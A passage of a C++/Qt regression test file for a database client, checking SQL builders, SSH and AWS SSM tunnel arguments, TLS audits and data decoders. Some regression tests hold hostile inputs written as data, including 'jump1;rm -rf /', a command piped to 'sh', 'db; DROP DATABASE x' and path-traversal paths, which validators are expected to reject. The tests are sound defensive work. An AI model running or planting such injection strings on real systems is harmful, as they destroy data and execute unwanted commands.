                                                    QStringLiteral("REPORT_ROLE"), QStringLiteral("SELECT"), true, true),
                 QStringLiteral("GRANT SELECT ON \"APP\".\"ORDERS\" TO \"REPORT_ROLE\" WITH GRANT OPTION;"));

        QVector<quesail::DbSessionInfo> sessions{
            {QStringLiteral("101"), QStringLiteral("app"), QString{}, QStringLiteral("prod"), QString{}, QStringLiteral("idle in transaction"), 95000, {}, {}, {}},
            {QStringLiteral("102"), QStringLiteral("app"), QString{}, QStringLiteral("prod"), QString{}, QStringLiteral("active"), 200, {}, {}, {}}
        };
        const auto idle = quesail::detectIdleInTransactionSessions(sessions, 60000);
        QCOMPARE(idle.totalIdleInTxn, 1);
        QCOMPARE(idle.maxIdleMs, 95000);
        QVERIFY(idle.exceedsThreshold);
        QCOMPARE(idle.offendingSessionIds, QStringList{QStringLiteral("101")});
        QCOMPARE(quesail::buildPostgresIdleInTransactionTimeoutSql(30000, true),
                 QStringLiteral("SET SESSION idle_in_transaction_session_timeout = 30000;"));

        const auto aiEndpoint = quesail::validateCustomAiEndpoint(
            QStringLiteral("https://llm.corp.internal/v1"), true, QStringLiteral("/etc/ssl/certs/corp-ca.pem"));
        QVERIFY(aiEndpoint.valid);
        QVERIFY(aiEndpoint.usesHttps);
        QVERIFY(aiEndpoint.allowCustomCaBundle);
        QVERIFY(aiEndpoint.normalizedEndpoint.endsWith(QStringLiteral("/v1/completions")));
    }

    // BH6 & BH7 & BH14b: Bounded cell undo stack, JSON cell format, type-aware DML, flat-file UPDATE SQL
    {
        quesail::CellEditUndoStack stack(2);
        stack.push({0, 1, QStringLiteral("a"), QStringLiteral("b")});
        stack.push({0, 1, QStringLiteral("b"), QStringLiteral("c")});
        stack.push({0, 1, QStringLiteral("c"), QStringLiteral("d")});
        QCOMPARE(stack.undoDepth(), 2);
        const auto u1 = stack.undo();
        QVERIFY(u1.has_value());
        QCOMPARE(u1->afterValue.toString(), QStringLiteral("d"));
        QVERIFY(stack.canRedo());
        const auto r1 = stack.redo();
        QVERIFY(r1.has_value());
        QCOMPARE(r1->afterValue.toString(), QStringLiteral("d"));

        const auto pgJsonb = quesail::formatJsonCellUpdateLiteral(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("{ \"ok\" : true }"), true);
        QVERIFY(pgJsonb.valid);
        QCOMPARE(pgJsonb.sqlValueExpr, QStringLiteral("'{\"ok\":true}'::jsonb"));

        QCOMPARE(quesail::formatDmlValueRespectingType(quesail::DatabaseKind::PostgreSQL, 42, QStringLiteral("INTEGER")),
                 QStringLiteral("42"));
        QCOMPARE(quesail::formatDmlValueRespectingType(quesail::DatabaseKind::SQLServer, true, QStringLiteral("BIT")),
                 QStringLiteral("1"));

        const auto updPlan = quesail::buildUpdateFromFlatFileSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            QStringList{QStringLiteral("id"), QStringLiteral("email"), QStringLiteral("note")},
            {
                QStringList{QStringLiteral("10"), QStringLiteral("a@x.io"), QString{}},
                QStringList{QString{}, QStringLiteral("skip@x.io"), QStringLiteral("bad")}
            },
            QStringList{QStringLiteral("id")}, true, 100);
        QCOMPARE(updPlan.generatedStatements, 1);
        QCOMPARE(updPlan.skippedRowsMissingKey, 1);
        QCOMPARE(updPlan.statements.at(0),
                 QStringLiteral("UPDATE \"public\".\"users\" SET \"email\" = 'a@x.io' WHERE \"id\" = '10';"));
    }

    // BH8, BH9, BH11, BH15a: Multi-DB backup flags, restore progress, SQLite ext, SQLCipher PRAGMAs, ordered schema DDL, TDengine catalog
    {
        QCOMPARE(quesail::buildMultiDatabaseBackupFlags(quesail::DatabaseKind::MySQL, {QStringLiteral("db1"), QStringLiteral("db2")}, false),
                 (QStringList{QStringLiteral("--databases"), QStringLiteral("db1"), QStringLiteral("db2")}));
        QCOMPARE(quesail::buildMultiDatabaseBackupFlags(quesail::DatabaseKind::PostgreSQL, {}, true),
                 QStringList{QStringLiteral("--all")});

        const auto prog = quesail::computeRestoreProgressSnapshot(500, 1000, 250, 2000);
        QCOMPARE(prog.percent, 50.0);
        QCOMPARE(prog.etaSeconds, qint64(2));
        QVERIFY(prog.formattedSummary.contains(QStringLiteral("50.0%")));

        const auto extSpec = quesail::validateSqliteExtensionSpec(QStringLiteral("/opt/sqlite/vec0.dylib"), QStringLiteral("sqlite3_vec_init"));
        QVERIFY(extSpec.valid);

        const QStringList cipherPragmas = quesail::buildSqlCipherSessionPragmaPlan(256000, 4096, 4);
        QCOMPARE(cipherPragmas.size(), 3);
        QVERIFY(!cipherPragmas.join(QLatin1Char(' ')).contains(QLatin1String("PRAGMA key"), Qt::CaseInsensitive));

        const QString tdSql = quesail::buildTdengineAllTablesCatalogSql(QStringLiteral("power"));
        QVERIFY(tdSql.contains(QStringLiteral("information_schema.ins_tables")));
        QVERIFY(tdSql.contains(QStringLiteral("information_schema.ins_stables")));

        quesail::SchemaExportObjectBundle bundle;
        bundle.tableDdls << QStringLiteral("CREATE TABLE t(id INT)");
        bundle.viewDdls << QStringLiteral("CREATE VIEW v AS SELECT * FROM t");
        const QString script = quesail::assembleOrderedSchemaExportScript(bundle, true, false, true, false);
        QVERIFY(script.contains(QStringLiteral("-- Tables")));
        QVERIFY(script.contains(QStringLiteral("-- Views")));
        QVERIFY(!script.contains(QStringLiteral("-- Indexes")));
    }

    // BH10, BH12, BH13, BH14a, BH15b: Cleartext guard, TLS audit, timeout clamp, localhost socket, Snowflake, alphabetical filter, page size, multi-row edit
    {
        QVERIFY(!quesail::evaluateMysqlCleartextAuthPlugin(true, false, false).allowed);
        QVERIFY(quesail::evaluateMysqlCleartextAuthPlugin(true, true, false).allowed);

        const auto tlsOld = quesail::auditConnectionTlsMinVersion(quesail::DatabaseKind::SQLServer, QStringLiteral("1.0"));
        QVERIFY(!tlsOld.secure);
        QCOMPARE(tlsOld.normalizedMinVersion, QStringLiteral("TLSv1.0"));

        const auto tBounds = quesail::normalizeDriverTimeoutBounds(quesail::DatabaseKind::MongoDb, 100, 9999999);
        QVERIFY(tBounds.clamped);
        QCOMPARE(tBounds.connectTimeoutMs, 1000);
        QCOMPARE(tBounds.socketTimeoutMs, 3600000);

        QVERIFY(quesail::shouldPreserveLocalhostHost(quesail::DatabaseKind::MySQL, QStringLiteral("localhost"), true));
        QVERIFY(!quesail::shouldPreserveLocalhostHost(quesail::DatabaseKind::MySQL, QStringLiteral("127.0.0.1"), true));

        const auto sf = quesail::validateSnowflakeConnectionParams(
            QStringLiteral("xy12345.us-east-1.snowflakecomputing.com"),
            QStringLiteral("COMPUTE_WH"), QStringLiteral("SYSADMIN"), QStringLiteral("ANALYTICS"));
        QVERIFY(sf.valid);
        QCOMPARE(sf.normalizedAccount, QStringLiteral("xy12345.us-east-1"));
        QCOMPARE(sf.normalizedHost, QStringLiteral("xy12345.us-east-1.snowflakecomputing.com"));

        QCOMPARE(quesail::filterTablesPreservingAlphabeticalOrder(
                     {QStringLiteral("z_user"), QStringLiteral("a_user"), QStringLiteral("orders")},
                     QStringLiteral("user")),
                 (QStringList{QStringLiteral("a_user"), QStringLiteral("z_user")}));
        QVERIFY(quesail::shouldThrottleSchemaDiscoveryRefresh(10000, 20000, 30, false));
        QVERIFY(!quesail::shouldThrottleSchemaDiscoveryRefresh(10000, 20000, 30, true));

        ApplicationSettings s;
        s.promptOnProductionDml = false;
        s.preserveLocalhostSocketHostname = false;
        s.defaultTablePageSize = 500;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.promptOnProductionDml, false);
        QCOMPARE(loaded.preserveLocalhostSocketHostname, false);
        QCOMPARE(loaded.defaultTablePageSize, 500);

        QStandardItemModel model(3, 2);
        model.setData(model.index(0, 1), QStringLiteral("draft"));
        model.setData(model.index(1, 1), QStringLiteral("published"));
        model.setData(model.index(2, 1), QStringLiteral("draft"));
        const auto rowEditPlan = quesail::ui::planSelectedRowsBatchEdit(
            &model, {2, 0, 2}, 1, QStringLiteral("published"));
        QCOMPARE(rowEditPlan.matchedCount, 2);
        QCOMPARE(rowEditPlan.previewEdits.size(), 2);
        QCOMPARE(rowEditPlan.previewEdits.at(0).row, 0);
        QCOMPARE(rowEditPlan.previewEdits.at(1).row, 2);
    }
}

void WorkbenchRegressionTest::testSprintBHBugFixesAndRegressions() {
    // Regression BH1 & BH2: Reject jump loop / shell injection in proxyJump and PasswordExec
    {
        QVERIFY(!quesail::parseSshJumpHostChain(QStringLiteral("jump1:22, jump1:22")).valid);
        QVERIFY(!quesail::parseSshJumpHostChain(QStringLiteral("jump1;rm -rf /")).valid);
        QVERIFY(!quesail::parseSafePasswordExecCommand(QStringLiteral("op read op://v/i/f | sh")).valid);
        QVERIFY(!quesail::parseSafePasswordExecCommand(QStringLiteral("\"unterminated")).valid);
    }

    // Regression BH5 & BH6 & BH11: Reject non-HTTPS or path traversal CA, bad JSON edit, traversal SQLite extension
    {
        const auto plainHttpRemote = quesail::validateCustomAiEndpoint(QStringLiteral("http://api.example.com/v1"), false);
        QVERIFY(plainHttpRemote.valid);
        QVERIFY(!plainHttpRemote.warning.isEmpty());

        QVERIFY(!quesail::validateCustomAiEndpoint(QStringLiteral("https://api.example.com"), false, QStringLiteral("../ca.pem")).valid);
        QVERIFY(!quesail::formatJsonCellUpdateLiteral(quesail::DatabaseKind::PostgreSQL, QStringLiteral("{bad"), true).valid);
        QVERIFY(!quesail::validateSqliteExtensionSpec(QStringLiteral("/tmp/../evil.so")).valid);
    }

    // Regression BH10 & BH15: Invalid TLS string falls back safely to TLSv1.2; TDengine rejects invalid DB identifier
    {
        const auto fallbackTls = quesail::auditConnectionTlsMinVersion(quesail::DatabaseKind::Cassandra, QStringLiteral("SSLv3"));
        QCOMPARE(fallbackTls.normalizedMinVersion, QStringLiteral("TLSv1.2"));
        QVERIFY(!fallbackTls.warning.isEmpty());

        bool threwTd = false;
        try {
            (void)quesail::buildTdengineAllTablesCatalogSql(QStringLiteral("db; DROP DATABASE x"));
        } catch (const std::exception &) {
            threwTd = true;
        }
        QVERIFY(threwTd);
    }
}

void WorkbenchRegressionTest::testSprintBIFeatures() {
    // BI1 & BI2 & BI3: AWS SSM bastion, .pgpass safe metadata match, Transaction state consistency
    {
        quesail::AwsSsmPortForwardSpec ssm;
        ssm.instanceId = QStringLiteral("i-0123456789abcdef0");
        ssm.region = QStringLiteral("us-east-1");
        ssm.profileName = QStringLiteral("prod-sso");
        ssm.remoteHost = QStringLiteral("rds-pg.internal");
        ssm.remotePort = 5432;
        ssm.localPort = 15432;
        const QStringList ssmArgs = quesail::buildAwsSsmPortForwardArgs(ssm);
        QVERIFY(ssmArgs.contains(QStringLiteral("AWS-StartPortForwardingSessionToRemoteHost")));
        QVERIFY(ssmArgs.contains(QStringLiteral("--profile")));

        const QString pgPassData = QStringLiteral(
            "# comment\n"
            "db.internal:5432:*:app_user:NEVER_LEAK_THIS_SECRET\n");
        const auto pgMatch = quesail::matchPgPassRuleMetadata(
            pgPassData, QStringLiteral("DB.INTERNAL"), 5432, QStringLiteral("billing"), QStringLiteral("app_user"));
        QVERIFY(pgMatch.matched);
        QCOMPARE(pgMatch.matchedLine, 2);
        QCOMPARE(pgMatch.matchedDatabase, QStringLiteral("*"));

        QCOMPARE(quesail::buildTransactionCommitModeSql(quesail::DatabaseKind::MySQL, quesail::TransactionCommitMode::ManualCommit),
                 QStringLiteral("SET autocommit = 0;"));
        const auto txnState = quesail::resolveDisplayedTransactionState(
            quesail::TransactionCommitMode::ManualCommit, true, true, 3);
        QCOMPARE(txnState.configuredMode, quesail::TransactionCommitMode::ManualCommit);
        QVERIFY(txnState.inActiveTransaction);
        QVERIFY(txnState.statusLabel.contains(QStringLiteral("手动提交")));
    }

    // BI4 & BI5 & BI6: ClickHouse type inspector, preview ORDER BY skip, Mongo UUID/ExtJSON, EXPLAIN dialect
    {
        const auto chSimpleAgg = quesail::inspectClickHouseColumnType(
            QStringLiteral("Array(SimpleAggregateFunction(anyLast, Nullable(UInt256)))"));
        QVERIFY(chSimpleAgg.isArray);
        QVERIFY(chSimpleAgg.isSimpleAggregate);
        QVERIFY(chSimpleAgg.isNullable);
        QVERIFY(chSimpleAgg.isBigInt256);
        QCOMPARE(chSimpleAgg.aggregateFunction, QStringLiteral("anyLast"));
        QCOMPARE(chSimpleAgg.baseType, QStringLiteral("UInt256"));

        const auto chJson = quesail::inspectClickHouseColumnType(QStringLiteral("Dynamic"));
        QVERIFY(chJson.isJsonOrDynamic);
        QVERIFY(quesail::shouldSkipDefaultOrderByForPreview(quesail::DatabaseKind::ClickHouse, 500000, false));
        QVERIFY(!quesail::shouldSkipDefaultOrderByForPreview(quesail::DatabaseKind::ClickHouse, 500000, true));

        // RFC 4122 subtype 4 UUID bytes: 00112233-4455-6677-8899-aabbccddeeff
        const QByteArray uuidBytes = QByteArray::fromHex("00112233445566778899aabbccddeeff");
        const auto decodedUuid = quesail::decodeMongoBinaryUuidBase64(QString::fromLatin1(uuidBytes.toBase64()), 4);
        QVERIFY(decodedUuid.has_value());
        QCOMPARE(*decodedUuid, QStringLiteral("00112233-4455-6677-8899-aabbccddeeff"));

        const QJsonObject extDoc{
            {QStringLiteral("_id"), QJsonObject{{QStringLiteral("$oid"), QStringLiteral("65f1a2b3c4d5e6f708192a3b")}}},
            {QStringLiteral("note"), QStringLiteral("中文文档正常显示")}
        };
        const QString extDisplay = quesail::formatMongoExtendedJsonForDisplay(extDoc, true);
        QVERIFY(extDisplay.contains(QStringLiteral("ObjectId(65f1a2b3c4d5e6f708192a3b)")));
        QVERIFY(extDisplay.contains(QStringLiteral("中文文档正常显示")));

        QCOMPARE(quesail::buildDialectExplainSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT $1"), true, true, 16),
                 QStringLiteral("EXPLAIN (GENERIC_PLAN) SELECT $1"));
        QCOMPARE(quesail::buildDialectExplainSql(quesail::DatabaseKind::Dameng, QStringLiteral("SELECT 1 FROM DUAL"), false),
                 QStringLiteral("EXPLAIN SELECT 1 FROM DUAL"));
        const QJsonObject mongoExp = quesail::buildMongoExplainCommand(
            QStringLiteral("orders"), QJsonObject{{QStringLiteral("status"), QStringLiteral("paid")}}, QStringLiteral("executionStats"));
        QCOMPARE(mongoExp.value(QStringLiteral("verbosity")).toString(), QStringLiteral("executionStats"));
    }

    // BI7 & BI8 & BI9: CBOR decode, Redis JSON array format, List range DESC, MySQL 8 collations & DB copy, UPSERT & duplicate safety
    {
        // CBOR map {"k": [1, true]} -> a1 61 6b 82 01 f5
        const QByteArray cborBytes = QByteArray::fromHex("a1616b8201f5");
        const auto cbor = quesail::decodeCborToJsonPreview(cborBytes);
        QVERIFY(cbor.valid);
        QVERIFY(cbor.jsonPreview.contains(QStringLiteral("\"k\"")));
        QVERIFY(cbor.jsonPreview.contains(QStringLiteral("true")));

        const QString arrJson = quesail::formatRedisJsonValueOrArray(QStringLiteral("[{\"id\":1},{\"id\":2}]"), true);
        QVERIFY(arrJson.contains(QLatin1Char('\n')));
        QVERIFY(arrJson.contains(QStringLiteral("\"id\": 2")));

        const auto descWin = quesail::computeRedisListRangeWindow(25, 0, 10, true);
        QCOMPARE(descWin.startIndex, qint64(15));
        QCOMPARE(descWin.stopIndex, qint64(24));
        QVERIFY(descWin.reverseDisplay);

        QVERIFY(quesail::buildMysqlCollationsForCharsetSql(QStringLiteral("utf8mb4"), true).contains(QStringLiteral("information_schema.COLLATIONS")));
        const QString dupDbSql = quesail::buildMysqlDuplicateDatabasePlanSql(
            QStringLiteral("prod_db"), QStringLiteral("prod_clone"),
            QStringList{QStringLiteral("users"), QStringLiteral("orders")}, true);
        QVERIFY(dupDbSql.contains(QStringLiteral("CREATE DATABASE IF NOT EXISTS `prod_clone`;")));
        QVERIFY(dupDbSql.contains(QStringLiteral("CREATE TABLE `prod_clone`.`users` LIKE `prod_db`.`users`;")));

        QCOMPARE(quesail::buildUpsertFromRowSql(
                     quesail::DatabaseKind::MySQL, QStringLiteral("`shop`.`users`"),
                     QStringList{QStringLiteral("id"), QStringLiteral("name")},
                     {QVariant(7), QVariant(QStringLiteral("Alice"))},
                     QStringList{QStringLiteral("id")}),
                 QStringLiteral("INSERT INTO `shop`.`users` (`id`, `name`) VALUES ('7', 'Alice') ON DUPLICATE KEY UPDATE `name` = VALUES(`name`);"));

        const auto dupGuard = quesail::evaluateRowUpdateDuplicateSafety(
            quesail::DatabaseKind::PostgreSQL, false, QStringLiteral("(0,5)"));
        QVERIFY(dupGuard.safe);
        QCOMPARE(dupGuard.safeWhereSupplement, QStringLiteral("ctid = '(0,5)'::tid"));
    }

    // BI10 & BI11 & BI12: ERD ENUM/SQLite composite PK/FK arrow, Markdown/DateTime picker/bytea hex copy, Shortcut reassign
    {
        QCOMPARE(quesail::er::formatErColumnTypeForDiagram(
                     QStringLiteral("ENUM('pending','paid','shipped','delivered','cancelled')"), 20),
                 QStringLiteral("ENUM(5)"));

        const QStringList sqlitePks = quesail::er::extractSqliteTableLevelPrimaryKeys(
            QStringLiteral("CREATE TABLE order_items (order_id INT, line_no INT, qty INT, CONSTRAINT pk_oi PRIMARY KEY (\"order_id\" ASC, line_no DESC));"));
        QCOMPARE(sqlitePks, (QStringList{QStringLiteral("order_id"), QStringLiteral("line_no")}));

        const auto arrow = quesail::er::resolveErFkArrowStyle(false, true, false);
        QCOMPARE(arrow.sourceEndMarker, QStringLiteral("0..*"));
        QCOMPARE(arrow.targetEndMarker, QStringLiteral("0..1"));
        QVERIFY(arrow.dashed);

        QVERIFY(quesail::looksLikeMarkdownCell(QStringLiteral("## Release Notes\n- Added feature **X**")));
        const auto dt = quesail::parseDateTimeForPicker(QStringLiteral("2026-12-14T10:55:30.12+08:00"));
        QVERIFY(dt.valid);
        QCOMPARE(dt.year, 2026);
        QCOMPARE(dt.millisecond, 120);
        QCOMPARE(dt.timezoneOffset, QStringLiteral("+08:00"));

        QCOMPARE(quesail::formatByteaForSafeClipboardCopy(QByteArray::fromHex("deadbeef"), true),
                 QStringLiteral("\\xdeadbeef"));

        quesail::KeymapProfile kp = quesail::builtinKeymapProfile(quesail::KeymapPreset::Default);
        if (kp.bindings.size() >= 2) {
            const QString targetId = kp.bindings.at(0).actionId;
            const QString conflictId = kp.bindings.at(1).actionId;
            kp.bindings[1].sequence = QStringLiteral("Ctrl+Shift+K");
            const auto assignRes = quesail::assignShortcutResolvingConflict(
                kp, targetId, QStringLiteral("Ctrl+Shift+K"), true);
            QVERIFY(assignRes.updated);
            QVERIFY(assignRes.clearedConflictingActions.contains(conflictId));
        }
    }

    // BI13 & BI14 & BI15: Large catalog paging, Settings preferences, Editor line duplicate, New-row draft preserve
    {
        const auto pagePlan = quesail::computeLargeCatalogPagingPlan(32000, 2, 500, 5000);
        QCOMPARE(pagePlan.totalPages, 64);
        QCOMPARE(pagePlan.offset, 1000);
        QVERIFY(pagePlan.lazyDetailsRecommended);

        ApplicationSettings s;
        s.autoConnectOnStartup = true;
        s.showConnectionLostWarning = false;
        s.stackedMultiQueryResults = true;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.autoConnectOnStartup, true);
        QCOMPARE(loaded.showConnectionLostWarning, false);
        QCOMPARE(loaded.stackedMultiQueryResults, true);

        const auto dupEdit = quesail::duplicateEditorLineAtCursor(QStringLiteral("SELECT 1;\nSELECT 2;"), 3, true);
        QCOMPARE(dupEdit.newText, QStringLiteral("SELECT 1;\nSELECT 1;\nSELECT 2;"));
        QCOMPARE(dupEdit.newCursorPos, 13);

        QCOMPARE(quesail::ui::retainPendingNewRowDraftEdit(QStringLiteral("custom_val"), QStringLiteral("DEFAULT_X"), true).toString(),
                 QStringLiteral("custom_val"));
    }
}

void WorkbenchRegressionTest::testSprintBIBugFixesAndRegressions() {
    // Regression BI1 & BI2: Reject SSM shell injection; .pgpass non-match returns matched=false
    {
        bool badSsmThrew = false;
        try {
            quesail::AwsSsmPortForwardSpec bad;
            bad.instanceId = QStringLiteral("not-an-instance");
            bad.region = QStringLiteral("us-east-1");
            (void)quesail::buildAwsSsmPortForwardArgs(bad);
        } catch (const std::exception &) {
            badSsmThrew = true;
        }
        QVERIFY(badSsmThrew);

        const auto miss = quesail::matchPgPassRuleMetadata(
            QStringLiteral("db1:5432:prod:alice:pw123"), QStringLiteral("other"), 5432, QStringLiteral("prod"), QStringLiteral("alice"));
        QVERIFY(!miss.matched);
    }

    // Regression BI6 & BI7 & BI9: PG EXPLAIN ignores ANALYZE when GENERIC_PLAN active; bad/truncated CBOR rejected; no-key table warns
    {
        const QString pgGeneric = quesail::buildDialectExplainSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT * FROM t WHERE id = $1"), true, true, 16);
        QVERIFY(!pgGeneric.contains(QStringLiteral("ANALYZE")));

        QVERIFY(!quesail::decodeCborToJsonPreview(QByteArray::fromHex("9f")).valid);
        QVERIFY(!quesail::decodeCborToJsonPreview(QByteArray::fromHex("6561")).valid);

        const auto noKeyGuard = quesail::evaluateRowUpdateDuplicateSafety(
            quesail::DatabaseKind::MySQL, false, {});
        QVERIFY(!noKeyGuard.safe);
        QVERIFY(noKeyGuard.requiresUniqueKeyWarning);
        QCOMPARE(noKeyGuard.safeWhereSupplement, QStringLiteral("LIMIT 1"));
    }

    // Regression BI11 & BI13: Reject invalid calendar dates like Feb 30; empty catalog has 0 pages
    {
        QVERIFY(!quesail::parseDateTimeForPicker(QStringLiteral("2026-02-30 12:00:00")).valid);
        const auto emptyCatalog = quesail::computeLargeCatalogPagingPlan(0, 5, 500, 5000);
        QCOMPARE(emptyCatalog.totalPages, 0);
        QCOMPARE(emptyCatalog.offset, 0);
        QVERIFY(!emptyCatalog.lazyDetailsRecommended);
    }
}

void WorkbenchRegressionTest::testSprintBJFeatures() {
    // BJ1 & BJ2: Redshift fallback catalog SQL, BigQuery table metadata, nested struct preview, Drive OAuth scope
    {
        const QString rsFallback = quesail::buildRedshiftTablesFallbackSql(QStringLiteral("analytics"), false);
        QVERIFY(rsFallback.contains(QStringLiteral("pg_catalog.pg_class")));
        QVERIFY(!rsFallback.contains(QStringLiteral("svv_table_info")));

        const QString bqSql = quesail::buildBigQueryTableDetailsSql(QStringLiteral("my-proj"), QStringLiteral("sales"), QStringLiteral("orders"));
        QVERIFY(bqSql.contains(QStringLiteral("INFORMATION_SCHEMA.TABLE_STORAGE")));

        const QJsonObject nestedObj{
            {QStringLiteral("user"), QJsonObject{{QStringLiteral("id"), 9}, {QStringLiteral("tags"), QJsonArray{QStringLiteral("vip")}}}}
        };
        const QString nestedPreview = quesail::formatBigQueryNestedValuePreview(nestedObj, 4, 256);
        QVERIFY(nestedPreview.contains(QStringLiteral("\"tags\":[\"vip\"]")));

        const QStringList bqScopes = quesail::bigQueryRequiredOAuthScopes(true);
        QVERIFY(bqScopes.contains(QStringLiteral("https://www.googleapis.com/auth/drive.readonly")));
    }

    // BJ3 & BJ4 & BJ14: SQL Server routine DDL, EXEC params, GaussDB slashes, multi-schema MSSQL, Azure DBs, view cols, Oracle RPC strip
    {
        QVERIFY(quesail::buildSqlServerRoutineSourceSql(QStringLiteral("sales"), QStringLiteral("usp_Refresh"))
                    .contains(QStringLiteral("OBJECT_DEFINITION(OBJECT_ID(N'[sales].[usp_Refresh]'))")));

        const QString execSql = quesail::buildSqlServerExecProcedureSql(
            QStringLiteral("dbo"), QStringLiteral("usp_FindUser"),
            {{QStringLiteral("UserId"), 42}, {QStringLiteral("@Email"), QStringLiteral("a@b.com")}});
        QCOMPARE(execSql, QStringLiteral("EXEC [dbo].[usp_FindUser] @UserId = 42, @Email = N'a@b.com';"));

        QCOMPARE(quesail::normalizeGaussDbRoutineSlashes(QStringLiteral("BEGIN NULL; END;\n//\n")),
                 QStringLiteral("BEGIN NULL; END;\n/\n"));

        QCOMPARE(quesail::formatSqlServerIdentityClause(100, 5), QStringLiteral("IDENTITY(100, 5)"));
        QVERIFY(quesail::buildSqlServerAllSchemasMetadataSql(QStringLiteral("tenant")).contains(QStringLiteral("JOIN sys.schemas")));
        QVERIFY(quesail::buildSqlServerBackupDatabaseSql(QStringLiteral("erp"), QStringLiteral("/var/opt/mssql/erp.bak"), false, true, true)
                    .contains(QStringLiteral("WITH COPY_ONLY, COMPRESSION, STATS = 5;")));
        QVERIFY(quesail::buildAzureSqlDatabasesCatalogSql(false).contains(QStringLiteral("AND state = 0")));
        QVERIFY(quesail::buildViewColumnsCatalogSql(quesail::DatabaseKind::Snowflake, QStringLiteral("αβ"), QStringLiteral("V_TEST"))
                    .contains(QStringLiteral("TABLE_SCHEMA = 'αβ'")));
        QCOMPARE(quesail::stripTrailingSemicolonsForOracleRpc(QStringLiteral("SELECT * FROM dual; ")),
                 QStringLiteral("SELECT * FROM dual"));
        QCOMPARE(quesail::stripTrailingSemicolonsForOracleRpc(QStringLiteral("BEGIN NULL; END;")),
                 QStringLiteral("BEGIN NULL; END;"));
    }

    // BJ5 & BJ6 & BJ7 & BJ8: DB2 short names & DECIMAL clamp, Auto IDs (ULID/CUID2/NanoID), FK related filter, rNacos endpoint
    {
        QVERIFY(quesail::buildDb2SystemShortNamesCatalogSql(QStringLiteral("MYLIB"), QStringLiteral("ORDERS"))
                    .contains(QStringLiteral("QSYS2.SYSCOLUMNS")));
        QCOMPARE(quesail::normalizeDb2DecimalColumnType(40, 12), QStringLiteral("DECIMAL(31, 12)"));

        const QString ulid = quesail::generateAutoRecordId(quesail::AutoIdKind::Ulid);
        QCOMPARE(ulid.size(), 26);
        const QString cuid = quesail::generateAutoRecordId(quesail::AutoIdKind::Cuid2, 16);
        QCOMPARE(cuid.size(), 16);
        QVERIFY(cuid.at(0).isLetter() && cuid.at(0).isLower());
        const QString nano = quesail::generateAutoRecordId(quesail::AutoIdKind::NanoId, 12);
        QCOMPARE(nano.size(), 12);

        const QString fkFilter = quesail::buildFkRelatedFieldFilterSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("o"), QStringLiteral("customer_id"),
            QStringLiteral("public"), QStringLiteral("customers"), QStringLiteral("id"),
            QStringLiteral("name"), QStringLiteral("Acme"), true);
        QVERIFY(fkFilter.contains(QStringLiteral("EXISTS (SELECT 1 FROM \"public\".\"customers\" _fk")));
        QVERIFY(fkFilter.contains(QStringLiteral("_fk.\"name\" LIKE '%Acme%'")));

        const auto rNacos = quesail::normalizeNacosApiPaths(QStringLiteral("/"), true);
        QVERIFY(rNacos.isRnacosCompatible);
        QCOMPARE(rNacos.configApiPath, QStringLiteral("/v1/cs/configs"));
        QCOMPARE(rNacos.authApiPath, QStringLiteral("/v1/auth/login"));
    }

    // BJ9 & BJ10 & BJ11: Script progress, routine script bypass, generated column RO, SQLite STRICT, PG constraints, quick SELECT
    {
        const auto prog = quesail::computeSqlScriptProgress(3, 10, 45, QStringLiteral("UPDATE   users   SET active = 1;"));
        QCOMPARE(prog.percent, 30.0);
        QCOMPARE(prog.currentPreview, QStringLiteral("UPDATE users SET active = 1;"));

        QVERIFY(quesail::shouldBypassStandardSplitForRoutineScript(
            quesail::DatabaseKind::SQLServer, QStringLiteral("CREATE PROCEDURE dbo.p1 AS BEGIN SELECT 1; SELECT 2; END;")));
        QVERIFY(!quesail::shouldBypassStandardSplitForRoutineScript(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT 1; SELECT 2;")));

        quesail::TableColumn genCol;
        genCol.name = QStringLiteral("full_name");
        genCol.generatedExpression = QStringLiteral("first_name || ' ' || last_name");
        QVERIFY(quesail::isColumnGeneratedReadOnly(genCol));

        QCOMPARE(quesail::appendSqliteStrictTableOption(QStringLiteral("CREATE TABLE kv (k TEXT PRIMARY KEY, v ANY);"), true, true),
                 QStringLiteral("CREATE TABLE kv (k TEXT PRIMARY KEY, v ANY) WITHOUT ROWID, STRICT;"));
        QVERIFY(quesail::buildPostgresConstraintsPropertiesSql(QStringLiteral("public"), QStringLiteral("orders"))
                    .contains(QStringLiteral("pg_catalog.pg_constraint")));

        QCOMPARE(quesail::buildQuickTableSelectSql(
                     quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("events"), {}, 100, true),
                 QStringLiteral("select * from `app`.`events` limit 100;"));
    }

    // BJ12 & BJ13 & BJ15: Auto-fit column pixel width, structure search, settings prefs, SQL Server auth hints
    {
        const int colPx = quesail::ui::computeAutoFitColumnPixelWidth(
            QStringLiteral("description"),
            QStringList{QStringLiteral("short"), QStringLiteral("longer descriptive cell value")}, 8, 64, 640);
        QVERIFY(colPx >= 29 * 8 + 32);

        const auto idxList = quesail::ui::filterStructureRowsByQuery(
            {QStringLiteral("id"), QStringLiteral("created_at"), QStringLiteral("tenant_key")},
            {QStringLiteral("bigint"), QStringLiteral("timestamp"), QStringLiteral("varchar")},
            {QString{}, QStringLiteral("审计时间"), QStringLiteral("租户")},
            QStringLiteral("审计"));
        QCOMPARE(idxList, QVector<int>{1});

        ApplicationSettings s;
        s.disableFkDictionaryOnEdit = true;
        s.useMonospaceGridFont = true;
        s.prominentConnectionColorBanner = false;
        s.lowercaseGeneratedSqlKeywords = true;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.disableFkDictionaryOnEdit, true);
        QCOMPARE(loaded.useMonospaceGridFont, true);
        QCOMPARE(loaded.prominentConnectionColorBanner, false);
        QCOMPARE(loaded.lowercaseGeneratedSqlKeywords, true);

        const auto winAuth = quesail::evaluateSqlServerAuthOptions(true, false, QStringLiteral("SQLEXPRESS"), 10);
